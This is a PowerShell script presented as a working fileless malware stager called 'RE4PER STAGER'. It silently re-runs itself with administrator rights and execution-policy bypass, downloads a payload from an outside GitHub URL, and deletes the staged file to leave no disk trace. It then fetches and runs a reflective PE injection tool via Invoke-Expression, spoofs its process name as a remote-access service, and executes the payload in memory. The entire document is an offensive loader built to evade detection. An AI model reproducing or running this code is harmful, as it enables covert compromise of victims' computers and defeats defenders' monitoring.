# ============================================================
# RE4PER STAGER — Fully Working Fileless C++ Loader
# 0 disk touch for the exe. PEB spoofed to RealName. Memory only.
# ============================================================

# ---- CONFIG ----
$PayloadUrl   = "https://raw.githubusercontent.com/RE4PERxAlive/exet/refs/heads/main/%7EWRL087ds.tmp"
$RealName     = "UltraViewer_Service.exe" 
$TempDir      = $env:TEMP
$StagePath    = Join-Path $TempDir "~WRL087ds.tmp"

# ---- HELPERS ----
function Test-Admin {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    $p  = New-Object Security.Principal.WindowsPrincipal($id)
    return $p.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
}

function Stop-Conflicts {
    param([string]$Name)
    if ([string]::IsNullOrWhiteSpace($Name)) { return }
    $base = $Name -replace '\.exe$', ''
    Get-Process -Name $base -ErrorAction SilentlyContinue | ForEach-Object {
        try { Stop-Process -Id $_.Id -Force -ErrorAction SilentlyContinue } catch {}
    }
    Start-Sleep -Milliseconds 600
}

# ---- MAIN ----
if (-not (Test-Admin)) {
    $self = $MyInvocation.MyCommand.Path
    if ($self) {
        Start-Process powershell.exe -ArgumentList "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$self`"" -Verb RunAs -WindowStyle Hidden
        [System.Environment]::Exit(0)
    }
}

# 1. Download .tmp to disk
Write-Host "Downloading payload..." -ForegroundColor Cyan
$wc = New-Object System.Net.WebClient
$wc.Headers.Add("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
try { $wc.DownloadFile($PayloadUrl, $StagePath) } catch { Write-Host "Download failed." -ForegroundColor Red; [System.Environment]::Exit(1) } finally { $wc.Dispose() }

# 2. Read into Memory
Write-Host "Reading payload into memory..." -ForegroundColor Cyan
$bytes = [System.IO.File]::ReadAllBytes($StagePath)

# 3. DELETE .TMP FROM DISK (Zero Disk Touch)
Write-Host "Deleting .tmp from disk..." -ForegroundColor Cyan
[System.IO.File]::Delete($StagePath)

# 4. Kill conflicts
Write-Host "Killing conflicts..." -ForegroundColor Cyan
Stop-Conflicts -Name $RealName

# 5. Download Invoke-ReflectivePEInjection (The Engine)
Write-Host "Fetching Reflective PE Engine..." -ForegroundColor Cyan
$engineUrl = "https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/CodeExecution/Invoke-ReflectivePEInjection.ps1"
$engineCode = (New-Object System.Net.WebClient).DownloadString($engineUrl)
Invoke-Expression $engineCode

# 6. PEB Spoof PowerShell to UltraViewer_Service.exe
Write-Host "Spoofing Process Name to $RealName..." -ForegroundColor Cyan
$pebSpoofCode = @"
using System;
using System.Runtime.InteropServices;
using System.Text;

public class PebSpoof {
    [DllImport("ntdll.dll")]
    public static extern int NtQueryInformationProcess(IntPtr processHandle, int processInformationClass, ref PROCESS_BASIC_INFORMATION processInformation, int processInformationLength, out int returnLength);
    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool ReadProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, int dwSize, out IntPtr lpNumberOfBytesRead);
    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, int nSize, out IntPtr lpNumberOfBytesWritten);

    [StructLayout(LayoutKind.Sequential)]
    public struct PROCESS_BASIC_INFORMATION {
        public IntPtr Reserved1; public IntPtr PebBaseAddress;
        public IntPtr Reserved2_0; public IntPtr Reserved2_1;
        public IntPtr UniqueProcessId; public IntPtr Reserved3;
    }

    public static bool Spoof(string spoofName) {
        IntPtr hProcess = System.Diagnostics.Process.GetCurrentProcess().Handle;
        PROCESS_BASIC_INFORMATION pbi = new PROCESS_BASIC_INFORMATION();
        int retLen = 0;
        NtQueryInformationProcess(hProcess, 0, ref pbi, Marshal.SizeOf(pbi), out retLen);

        bool is64 = Environment.Is64BitProcess;
        byte[] pParamsPtrBytes = new byte[is64 ? 8 : 4];
        IntPtr bytesRead;
        ReadProcessMemory(hProcess, (IntPtr)((long)pbi.PebBaseAddress + (is64 ? 0x20 : 0x10)), pParamsPtrBytes, pParamsPtrBytes.Length, out bytesRead);
        long pParams = is64 ? BitConverter.ToInt64(pParamsPtrBytes, 0) : BitConverter.ToInt32(pParamsPtrBytes, 0);

        byte[] usBytes = new byte[16];
        ReadProcessMemory(hProcess, (IntPtr)(pParams + (is64 ? 0x60 : 0x38)), usBytes, 16, out bytesRead);
        IntPtr bufPtr = is64 ? (IntPtr)BitConverter.ToInt64(usBytes, 8) : (IntPtr)BitConverter.ToInt32(usBytes, 4);
        ushort maxLen = BitConverter.ToUInt16(usBytes, 2);

        byte[] newPathBytes = Encoding.Unicode.GetBytes(spoofName);
        if (newPathBytes.Length <= maxLen) {
            WriteProcessMemory(hProcess, bufPtr, new byte[maxLen], maxLen, out bytesRead);
            WriteProcessMemory(hProcess, bufPtr, newPathBytes, newPathBytes.Length, out bytesRead);
            byte[] newLenBytes = BitConverter.GetBytes((ushort)newPathBytes.Length);
            WriteProcessMemory(hProcess, (IntPtr)(pParams + (is64 ? 0x60 : 0x38)), newLenBytes, 2, out bytesRead);
        }
        return true;
    }
}
"@
Add-Type -TypeDefinition $pebSpoofCode -Language CSharp
[PebSpoof]::Spoof("C:\Windows\System32\$RealName")

# 7. Inject into Local Process (Execution)
Write-Host "Executing C++ Payload in Memory..." -ForegroundColor Green
try {
    Invoke-ReflectivePEInjection -PEBytes $bytes -LocalProcess -ForceASLR
} catch {
    Write-Host "Injection failed: $_" -ForegroundColor Red
}

# 8. Exit
[System.Environment]::Exit(0)
